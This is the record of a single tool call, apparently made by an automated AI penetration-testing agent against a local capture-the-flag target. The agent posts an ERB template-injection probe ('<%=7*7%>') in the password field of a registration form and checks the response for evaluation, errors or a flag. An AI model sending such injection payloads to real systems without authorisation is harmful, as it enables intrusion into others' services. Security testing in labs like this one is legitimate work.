# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 完成password字段最后一类SSTI payload验证","directly_call_identifier":"ssti_reg_pass_erb_final","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=28riKaIYmZS944mHRVXUWTaoQZdyaf6l","https":"auto","keyword":"49","method":"POST","post-params":"csrfmiddlewaretoken=WFh7mF3LRSkk7J5rkrH9rNHG3VcfkhPNODyfWFBz3H2j1DhY1cuTdwHUJKfDkmLY\u0026name=testuser\u0026password=\u003c%=7*7%\u003e","redirect-times":0,"regexp-match":"49|\u003c%=7\\*7%\u003e|TemplateSyntaxError|UndefinedError|Traceback|RuntimeError|flag\\{","show-request":"no","timeout":10,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"identifier":"ssti_reg_pass_erb_test","next_movements":[{"id":"ssti_reg_pass_erb","op":"done"}]}
```

